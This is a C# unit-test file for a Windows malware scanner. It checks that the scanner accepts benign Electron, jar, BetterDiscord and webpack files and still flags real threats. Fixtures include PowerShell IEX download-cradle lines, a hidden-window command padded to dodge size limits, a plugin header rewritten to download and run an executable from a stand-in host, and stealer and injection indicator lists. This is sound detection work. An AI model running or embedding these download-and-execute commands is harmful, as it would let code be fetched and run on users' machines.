using System.Collections.Generic;
using System.IO;
using System.IO.Compression;
using System.Linq;
using System.Security.Cryptography;
using System.Text;
using KovertShield.Core;
using KovertShield.Core.Scanning;
using KovertShield.Core.Scanning.Modules;
using KovertShield.Core.Security;
using Xunit;

namespace KovertShield.Tests;

/// <summary>
/// The false positives and scan failures from the Dec 2026 scan review (intel/notes/guides/scan-review-2026-12.md):
/// FiveM's libcef.dll, Electron's download cache, an IntelliJ plug-in jar, a Streamlabs webpack bundle, a
/// BetterDiscord plugin, the Full scan's event-log query and Defender timeouts on big archives.
/// </summary>
public class ScanReviewFixTests : IDisposable
{
    private readonly string _dir = Path.Combine(Path.GetTempPath(), "ks-review-" + Guid.NewGuid().ToString("N"));

    public ScanReviewFixTests() => Directory.CreateDirectory(_dir);

    public void Dispose()
    {
        try { Directory.Delete(_dir, true); } catch { }
    }

    // ------------------------------------------------------------------ 1. Chromium runtimes

    private string BigFile(string folder, string name, long size = AppBundles.BrowserRuntimeMinBytes + 1)
    {
        Directory.CreateDirectory(folder);
        var p = Path.Combine(folder, name);
        using var f = File.Create(p);
        f.SetLength(size);
        return p;
    }

    [Fact]
    public void Electron_app_runtime_is_recognised_by_its_resources_and_data_files()
    {
        var app = Path.Combine(_dir, "SomeApp");
        var exe = BigFile(app, "SomeApp.exe");
        File.WriteAllText(Path.Combine(app, "icudtl.dat"), "x");
        File.WriteAllText(Path.Combine(app, "v8_context_snapshot.bin"), "x");
        Directory.CreateDirectory(Path.Combine(app, "resources"));
        File.WriteAllText(Path.Combine(app, "resources", "app.asar"), "x");
        Assert.True(AppBundles.IsBrowserRuntime(exe));
    }

    [Fact]
    public void A_runtime_needs_chromium_files_beside_it()
    {
        var app = Path.Combine(_dir, "Lonely");
        var exe = BigFile(app, "SomeApp.exe");
        Directory.CreateDirectory(Path.Combine(app, "resources"));
        File.WriteAllText(Path.Combine(app, "resources", "app.asar"), "x");
        Assert.False(AppBundles.IsBrowserRuntime(exe)); // no icudtl.dat / snapshot
    }

    [Fact]
    public void A_small_file_never_counts_as_a_runtime()
    {
        var app = Path.Combine(_dir, "Small");
        var exe = BigFile(app, "electron.exe", 1024 * 1024);
        File.WriteAllText(Path.Combine(app, "icudtl.dat"), "x");
        File.WriteAllText(Path.Combine(app, "v8_context_snapshot.bin"), "x");
        Directory.CreateDirectory(Path.Combine(app, "resources"));
        File.WriteAllText(Path.Combine(app, "resources", "app.asar"), "x");
        Assert.False(AppBundles.IsBrowserRuntime(exe));
    }

    [Fact]
    public void Archive_neighbours_stand_in_for_files_on_disk()
    {
        // ArchiveInspector extracts electron.exe alone into a temp folder.
        var exe = BigFile(Path.Combine(_dir, "extract"), "electron.exe");
        Assert.False(AppBundles.IsBrowserRuntime(exe));
        using (AppBundles.ArchiveSiblings(new[] { "electron.exe", "icudtl.dat", "v8_context_snapshot.bin", "default_app.asar" }))
            Assert.True(AppBundles.IsBrowserRuntime(exe));
        Assert.False(AppBundles.IsBrowserRuntime(exe)); // reset afterwards
    }

    [Fact]
    public void Zip_neighbours_are_the_same_folder_and_its_resources()
    {
        using var ms = new MemoryStream();
        using (var zip = new ZipArchive(ms, ZipArchiveMode.Create, true))
            foreach (var n in new[] { "electron.exe", "icudtl.dat", "resources/default_app.asar", "locales/en-US.pak", "other/deep/x.dll" })
                zip.CreateEntry(n);
        ms.Position = 0;
        using var read = new ZipArchive(ms, ZipArchiveMode.Read);
        var names = ArchiveInspector.NeighbourNames(read, "electron.exe").ToList();
        Assert.Contains("icudtl.dat", names);
        Assert.Contains("default_app.asar", names);
        Assert.DoesNotContain("en-US.pak", names);
        Assert.DoesNotContain("x.dll", names);
    }

    [Fact]
    public void Browser_engine_groups_are_dropped_but_exfiltration_stays()
    {
        var hits = new Dictionary<IndicatorGroup, List<string>>
        {
            [IndicatorGroup.Injection] = new() { "WriteProcessMemory", "CreateRemoteThread", "VirtualAllocEx" },
            [IndicatorGroup.Stealer] = new() { "Login Data", "Local State", "CryptUnprotectData" },
            [IndicatorGroup.Keyboard] = new() { "GetAsyncKeyState", "SetWindowsHookExW" },
            [IndicatorGroup.Exfil] = new() { "discord.com/api/webhooks" },
        };
        var kept = AppBundles.WithoutBrowserEngineGroups(hits);
        Assert.Equal(new[] { IndicatorGroup.Exfil }, kept.Keys.ToArray());
        var ev = new FileEvidence(@"C:\x\libcef.dll");
        FileAnalyzer.AddIndicatorSignals(ev, kept);
        Assert.DoesNotContain(ev.Signals, s => s.Kind is SignalKind.Stealer or SignalKind.Keylogger or SignalKind.Injection);
        Assert.Contains(ev.Signals, s => s.Kind == SignalKind.Exfil);
    }

    // ------------------------------------------------------------------ 2. Electron's download cache

    private (string Zip, string Sha) ElectronCacheZip(string localAppData, string name = "electron-v33.4.11-win32-x64.zip")
    {
        var folder = Path.Combine(localAppData, "electron", "Cache", "4b092cc678b6ff84");
        Directory.CreateDirectory(folder);
        var zip = Path.Combine(folder, name);
        File.WriteAllBytes(zip, Encoding.ASCII.GetBytes("PK fake electron " + name));
        var sha = Convert.ToHexString(SHA256.HashData(File.ReadAllBytes(zip)));
        return (zip, sha);
    }

    [Fact]
    public void Electron_cache_zip_matching_its_checksum_list_is_official()
    {
        var lad = Path.Combine(_dir, "Local");
        var (zip, sha) = ElectronCacheZip(lad);
        File.WriteAllText(Path.Combine(Path.GetDirectoryName(zip)!, "SHASUMS256.txt"),
            $"0000000000000000000000000000000000000000000000000000000000000000 *electron-v33.4.11-linux-x64.zip\n{sha.ToLowerInvariant()} *electron-v33.4.11-win32-x64.zip\n");
        Assert.Equal("v33.4.11", AppBundles.ElectronCacheRelease(zip, sha, lad));
    }

    [Fact]
    public void Electron_cache_zip_with_a_different_hash_is_not_official()
    {
        var lad = Path.Combine(_dir, "Local");
        var (zip, sha) = ElectronCacheZip(lad);
        File.WriteAllText(Path.Combine(Path.GetDirectoryName(zip)!, "SHASUMS256.txt"),
            $"{new string('a', 64)} *electron-v33.4.11-win32-x64.zip\n");
        Assert.Null(AppBundles.ElectronCacheRelease(zip, sha, lad));
    }

    [Fact]
    public void Checksum_for_another_file_name_does_not_count()
    {
        var lad = Path.Combine(_dir, "Local");
        var (zip, sha) = ElectronCacheZip(lad);
        File.WriteAllText(Path.Combine(Path.GetDirectoryName(zip)!, "SHASUMS256.txt"), $"{sha} *electron-v33.4.11-win32-ia32.zip\n");
        Assert.Null(AppBundles.ElectronCacheRelease(zip, sha, lad));
    }

    [Fact]
    public void An_electron_named_zip_outside_the_cache_is_not_official()
    {
        var lad = Path.Combine(_dir, "Local");
        var elsewhere = Path.Combine(_dir, "Downloads");
        Directory.CreateDirectory(elsewhere);
        var zip = Path.Combine(elsewhere, "electron-v33.4.11-win32-x64.zip");
        File.WriteAllText(zip, "PK");
        var sha = Convert.ToHexString(SHA256.HashData(File.ReadAllBytes(zip)));
        File.WriteAllText(Path.Combine(elsewhere, "SHASUMS256.txt"), $"{sha} *electron-v33.4.11-win32-x64.zip\n");
        Assert.Null(AppBundles.ElectronCacheRelease(zip, sha, lad));
    }

    // ------------------------------------------------------------------ 3. Java archives and binary "scripts"

    [Fact]
    public void Jar_class_files_are_not_read_as_powershell()
    {
        var jar = Path.Combine(_dir, "intellij.ml.llm.inlinePromptDetector.jar");
        using (var zip = ZipFile.Open(jar, ZipArchiveMode.Create))
        {
            // Class names and bytecode that used to read as "IEX" and "-w h" once the jar was decoded as text.
            using (var s = new StreamWriter(zip.CreateEntry("com/x/InlinePromptHiddenByUserReason.class").Open(), Encoding.Latin1))
                s.Write("\xCA\xFE\xBA\xBE\x00\x00\x00\x41 iex -w hidden InlinePromptHiddenByUserReason powershell \x01\x02\x03");
            using (var s = new StreamWriter(zip.CreateEntry("META-INF/MANIFEST.MF").Open()))
                s.Write("Manifest-Version: 1.0\n");
        }
        var signals = FileAnalyzer.JarContent(jar, new FileInfo(jar).Length, userWritable: true);
        Assert.DoesNotContain(signals, s => s.Kind == SignalKind.ScriptIndicators);
    }

    [Fact]
    public void Scripts_inside_a_jar_are_still_checked()
    {
        var jar = Path.Combine(_dir, "dropper.jar");
        using (var zip = ZipFile.Open(jar, ZipArchiveMode.Create))
        using (var s = new StreamWriter(zip.CreateEntry("run.ps1").Open()))
            s.Write("powershell -w hidden -c \"IEX (New-Object Net.WebClient).DownloadString('http://x/y')\"");
        var signals = FileAnalyzer.JarContent(jar, new FileInfo(jar).Length, userWritable: true);
        Assert.Contains(signals, s => s.Kind == SignalKind.ScriptIndicators && s.Reason.Contains("IEX"));
    }

    [Fact]
    public void A_java_archive_is_not_matched_against_rules_for_python_programs()
    {
        // PyCharm's app.jar lists Python package names, stored uncompressed (Dec 15 2026 clean-PC scan).
        const string names = "browser_cookie3 dhooks robloxpy discord_webhook telebot win32crypt";
        var jar = Path.Combine(_dir, "app.jar");
        using (var zip = ZipFile.Open(jar, ZipArchiveMode.Create))
        using (var s = new StreamWriter(zip.CreateEntry("python/packages.txt", CompressionLevel.NoCompression).Open()))
            s.Write(names);
        var rulesLoaded = KovertIntel.Match(Encoding.ASCII.GetBytes(names), "script", false, true).Count > 0;
        var signals = FileAnalyzer.JarContent(jar, new FileInfo(jar).Length, userWritable: false);
        Assert.DoesNotContain(signals, s => s.Kind == SignalKind.IntelRule && s.Reason.Contains("Python"));
        // A script inside is still matched as a script (rules for scripts see its text).
        var dropper = Path.Combine(_dir, "mod.jar");
        using (var zip = ZipFile.Open(dropper, ZipArchiveMode.Create))
        using (var s = new StreamWriter(zip.CreateEntry("run.js").Open()))
            s.Write("import " + names.Replace(" ", "\nimport "));
        var inside = FileAnalyzer.JarContent(dropper, new FileInfo(dropper).Length, userWritable: true);
        if (rulesLoaded) Assert.Contains(inside, s => s.Kind == SignalKind.IntelRule);
    }

    [Fact]
    public void Binary_text_is_recognised()
    {
        var rnd = new Random(7);
        var bytes = new byte[20000];
        rnd.NextBytes(bytes);
        Assert.True(FileAnalyzer.LooksBinary(Encoding.UTF8.GetString(bytes)));
        Assert.False(FileAnalyzer.LooksBinary("Write-Host 'hi'\r\n\tGet-ChildItem C:\\ | Out-Null\f\n"));
        Assert.False(FileAnalyzer.LooksBinary(""));
    }

    [Fact]
    public void A_script_padded_with_zeros_is_still_read_as_a_script()
    {
        // The size-limit trick: a hidden-window command after megabytes of zero bytes (self-test, Dec 15 2026).
        var padded = "Write-Output 'start'\r\n" + new string('\0', 200_000) + "\r\npowershell.exe -NoProfile -WindowStyle Hidden -Command x\r\n";
        Assert.False(FileAnalyzer.LooksBinary(padded));
        Assert.False(FileAnalyzer.LooksBinary(new string('\0', 70_000)));
        var rnd = new Random(11);
        var bytes = new byte[40000];
        rnd.NextBytes(bytes);
        for (int i = 0; i < bytes.Length; i += 2) bytes[i] = 0; // a program's mix of zeros and other bytes
        Assert.True(FileAnalyzer.LooksBinary(Encoding.Latin1.GetString(bytes)));
    }

    // ------------------------------------------------------------------ 4. BetterDiscord plugins

    private const string BdPlugin = """
        /**
         * @name BetterFormattingRedux
         * @author Zerebos
         * @version 2.3.31
         */
        /*@cc_on
        @if (@_jscript)
            var shell = WScript.CreateObject("WScript.Shell");
            var fs = new ActiveXObject("Scripting.FileSystemObject");
            var pathPlugins = shell.ExpandEnvironmentStrings("%APPDATA%\\BetterDiscord\\plugins");
            var pathSelf = WScript.ScriptFullName;
            if (shell.Popup("Should I copy myself to BetterDiscord's plugins folder for you?", 0, "Do you need some help?", 0x34) === 6) {
                fs.CopyFile(pathSelf, fs.BuildPath(pathPlugins, fs.GetFileName(pathSelf)), true);
                shell.Exec("explorer " + pathPlugins);
            }
            WScript.Quit();
        @else@*/
        module.exports = class BetterFormattingRedux {
            reverse(t) { return t.split("").reverse().join(""); }
            start() { BdApi.UI.showToast("started"); }
        };
        /*@end@*/
        """;

    private static string BdPath(string root) => Path.Combine(root, "BetterDiscord", "plugins", "BetterFormattingRedux.plugin.js");

    [Fact]
    public void BetterDiscord_install_header_is_not_a_dropper()
    {
        var found = ScriptHeuristics.Analyze(BdPlugin, ".js", BdPath(@"C:\Users\someone\AppData\Roaming"));
        Assert.Empty(found);
    }

    [Fact]
    public void The_same_header_elsewhere_is_still_flagged()
    {
        var found = ScriptHeuristics.Analyze(BdPlugin, ".js", @"C:\Users\someone\Downloads\invoice.js");
        Assert.Contains(found, f => f.Kind == SignalKind.ScriptPayload);
    }

    [Fact]
    public void A_plugin_whose_header_downloads_is_checked_as_it_is()
    {
        var evil = BdPlugin.Replace("WScript.Quit();",
            "var x = new ActiveXObject(\"MSXML2.XMLHTTP\"); x.open(\"GET\",\"http://x/p.exe\",false); x.send(); shell.Run(\"p.exe\"); WScript.Quit();");
        var found = ScriptHeuristics.Analyze(evil, ".js", BdPath(@"C:\Users\someone\AppData\Roaming"));
        Assert.Contains(found, f => f.Kind == SignalKind.ScriptPayload);
    }

    [Fact]
    public void Code_after_the_header_is_still_checked()
    {
        var evil = BdPlugin.Replace("start() {", "start() { var w = WScript.CreateObject(\"WScript.Shell\"); w.Run(\"powershell -c x\");");
        var found = ScriptHeuristics.Analyze(evil, ".js", BdPath(@"C:\Users\someone\AppData\Roaming"));
        Assert.Contains(found, f => f.Kind == SignalKind.ScriptPayload);
    }

    // ------------------------------------------------------------------ 5. webpack bundles

    private static string VendorBundle()
    {
        var sb = new StringBuilder("(window.webpackJsonp=window.webpackJsonp||[]).push([[1],{");
        for (int i = 0; i < 20; i++) sb.Append($"f{i}:function(a){{return String.fromCharCode(a+{i})}},");
        sb.Append("font:\"").Append(new string('A', 6000)).Append("\",");
        // Minified: one very long line, as webpack writes it (thousands of short repeated lines would be junk padding).
        while (sb.Length < 1_100_000) sb.Append("function(e,t,n){\"use strict\";var r=n(12);e.exports=function(){return r}},");
        return sb.Append("}]);").ToString();
    }

    [Fact]
    public void Webpack_vendor_bundle_of_an_installed_app_is_not_obfuscation()
    {
        var path = Path.Combine(KnownLocations.AppData, "slobs-client", "bundles", "1.21.8", "vendors~renderer.36fe40202e38760e979c.js");
        var found = ScriptHeuristics.Analyze(VendorBundle(), ".js", path);
        Assert.DoesNotContain(found, f => f.Kind == SignalKind.Obfuscated);
    }

    [Fact]
    public void The_same_bundle_in_Downloads_gets_no_exemption()
    {
        var path = Path.Combine(KnownLocations.Downloads, "vendors~renderer.36fe40202e38760e979c.js");
        var found = ScriptHeuristics.Analyze(VendorBundle(), ".js", path);
        Assert.Contains(found, f => f.Kind == SignalKind.Obfuscated);
    }

    [Fact]
    public void A_small_file_named_like_a_bundle_gets_no_exemption()
    {
        var text = "var w=window.webpackJsonp;" + string.Concat(Enumerable.Range(0, 20).Select(i => $"String.fromCharCode({i});"));
        Assert.False(AppBundles.IsWebpackBundle(Path.Combine(KnownLocations.AppData, "app", "vendors~main.js"), text));
    }

    // ------------------------------------------------------------------ 7. removal guardrail

    [Fact]
    public void Manual_only_findings_are_never_preselected()
    {
        var fix = new FixAction("Quarantine", _ => Task.FromResult(FixResult.Ok("ok")));
        var guarded = new Finding { Severity = Severity.Critical, Fix = fix, ManualOnly = true };
        var normal = new Finding { Severity = Severity.Critical, Fix = fix };
        Assert.True(guarded.CanFix);          // the user can still fix it by hand
        Assert.False(guarded.AutoSelect);     // but never as part of Select all / Fix all
        Assert.True(normal.AutoSelect);
    }

    [Fact]
    public void Sideloading_shape_or_hard_evidence_gets_no_benefit_of_the_doubt()
    {
        var path = Path.Combine(_dir, "app", "version.dll");
        Assert.Null(AppBundles.SignedAppHome(path, new[] { new Signal(SignalKind.SideloadedDll, 40, "x") }));
        Assert.Null(AppBundles.SignedAppHome(path, new[] { new Signal(SignalKind.KnownBad, 100, "x") }));
        Assert.Null(AppBundles.SignedAppHome(path, new[] { new Signal(SignalKind.IntelRule, 60, "YARA rule x") }));
        Assert.True(AppBundles.HasHardEvidence(new[] { new Signal(SignalKind.DefenderDetection, 100, "x") }));
        Assert.False(AppBundles.HasHardEvidence(new[] { new Signal(SignalKind.Stealer, 30, "x"), new Signal(SignalKind.Unsigned, 10, "x") }));
    }

    [Fact]
    public void Files_in_Downloads_are_never_guarded()
    {
        var p = Path.Combine(KnownLocations.Downloads, "SomeGame", "bin", "x.dll");
        Assert.Null(AppBundles.SignedAppHome(p, new[] { new Signal(SignalKind.Stealer, 30, "x") }));
    }

    /// <summary>
    /// An app folder outside %TEMP% (the guard never trusts Temp), under the test binaries. One empty folder sits in
    /// between: the guard looks up to three folders up for a signed program, and the test folder itself holds
    /// Microsoft-signed testhost.exe, which would make every test app look like part of a signed install.
    /// </summary>
    private static string AppFolder(string name)
    {
        var dir = Path.Combine(AppContext.BaseDirectory, "ks-homes-" + Guid.NewGuid().ToString("N")[..8], name);
        Directory.CreateDirectory(Path.Combine(dir, "bin"));
        for (int i = 0; i < 10; i++) File.WriteAllText(Path.Combine(dir, "bin", $"part{i}.dll"), "MZ");
        return dir;
    }

    private static bool UnderTemp(string path) => KnownLocations.IsUnder(path, KnownLocations.Temp);

    [Fact]
    public void A_folder_of_unsigned_programs_is_not_a_signed_app_home()
    {
        var app = AppFolder("unsigned");
        try
        {
            File.WriteAllText(Path.Combine(app, "Tool.exe"), "MZ not signed");
            Assert.Null(AppBundles.SignedAppHome(Path.Combine(app, "bin", "part0.dll"), new[] { new Signal(SignalKind.Stealer, 30, "x") }));
        }
        finally { Directory.Delete(Path.GetDirectoryName(app)!, true); }
    }

    [Fact]
    public void A_file_beside_a_signed_program_is_guarded()
    {
        // The test host is a Microsoft-signed program: a copy keeps its embedded signature.
        var signed = Environment.ProcessPath;
        if (signed is null || !Core.Native.FileTrust.CheckUncached(signed).IsTrusted || Core.Native.FileTrust.CheckUncached(signed).ViaCatalog) return;
        var app = AppFolder("signed");
        try
        {
            if (UnderTemp(app)) return; // a local run from a temp folder: nothing to show
            File.Copy(signed, Path.Combine(app, "Launcher.exe"));
            var home = AppBundles.SignedAppHome(Path.Combine(app, "bin", "part0.dll"), new[] { new Signal(SignalKind.Stealer, 30, "x") });
            Assert.NotNull(home);
            Assert.Contains("Launcher", home);
            // ...but not when the same file also matches a malware rule
            Assert.Null(AppBundles.SignedAppHome(Path.Combine(app, "bin", "part0.dll"), new[] { new Signal(SignalKind.IntelRule, 60, "rule") }));
        }
        finally { Directory.Delete(Path.GetDirectoryName(app)!, true); }
    }

    // ------------------------------------------------------------------ 8. Full scan event-log query

    [Theory]
    [InlineData(null, 0, "*")]
    [InlineData("EventID=4688", 0, "*[System[(EventID=4688)]]")]
    [InlineData(null, 3, "*[System[TimeCreated[timediff(@SystemTime) <= 259200000]]]")]
    [InlineData("EventID=4103 or EventID=4104", 3, "*[System[(EventID=4103 or EventID=4104) and TimeCreated[timediff(@SystemTime) <= 259200000]]]")]
    public void Event_log_queries_build_for_every_scan_mode(string? ids, int days, string expected) =>
        Assert.Equal(expected, EventLogHunt.Query(ids, days));

    // ------------------------------------------------------------------ 9. Defender time limits

    [Fact]
    public void Defender_waits_longer_for_big_archives_and_skips_huge_ones()
    {
        const long MB = 1024 * 1024;
        Assert.Equal(TimeSpan.FromSeconds(60), HeuristicsModule.DefenderTimeout(@"C:\x\a.exe", 40 * MB));
        Assert.Equal(TimeSpan.FromSeconds(150), HeuristicsModule.DefenderTimeout(@"C:\x\a.exe", 300 * MB));
        Assert.Equal(TimeSpan.FromSeconds(60), HeuristicsModule.DefenderTimeout(@"C:\x\small.zip", 40 * MB));
        Assert.Equal(TimeSpan.FromSeconds(180), HeuristicsModule.DefenderTimeout(@"C:\x\ml-llm.zip", 86 * MB));
        Assert.Equal(TimeSpan.FromSeconds(300), HeuristicsModule.DefenderTimeout(@"C:\x\big.jar", 250 * MB));
        Assert.Null(HeuristicsModule.DefenderTimeout(@"C:\x\huge.zip", 2048 * MB));
    }

    // ------------------------------------------------------------------ AutoHotkey's own interpreter

    [Fact]
    public void Only_AutoHotkeys_own_interpreter_drops_the_hotkey_api_lists()
    {
        // A Windows program renamed to AutoHotkey64.exe: its version information isn't AutoHotkey's.
        var fake = Path.Combine(_dir, "AutoHotkey64.exe");
        File.Copy(Path.Combine(Environment.SystemDirectory, "where.exe"), fake);
        Assert.False(AppBundles.IsStockAutoHotkey(fake, PeAnalyzer.Analyze(fake)));
        // Any other name is never the interpreter.
        var other = Path.Combine(_dir, "hotkeys.exe");
        File.Copy(fake, other);
        Assert.False(AppBundles.IsStockAutoHotkey(other, PeAnalyzer.Analyze(other)));
        // Raw-data resources (where compiled scripts live) are read from the resource table.
        Assert.Null(PeAnalyzer.HasRawDataResources(Encoding.ASCII.GetBytes("not a program at all, just text")));
        Assert.NotNull(PeAnalyzer.HasRawDataResources(File.ReadAllBytes(fake)));
    }
}
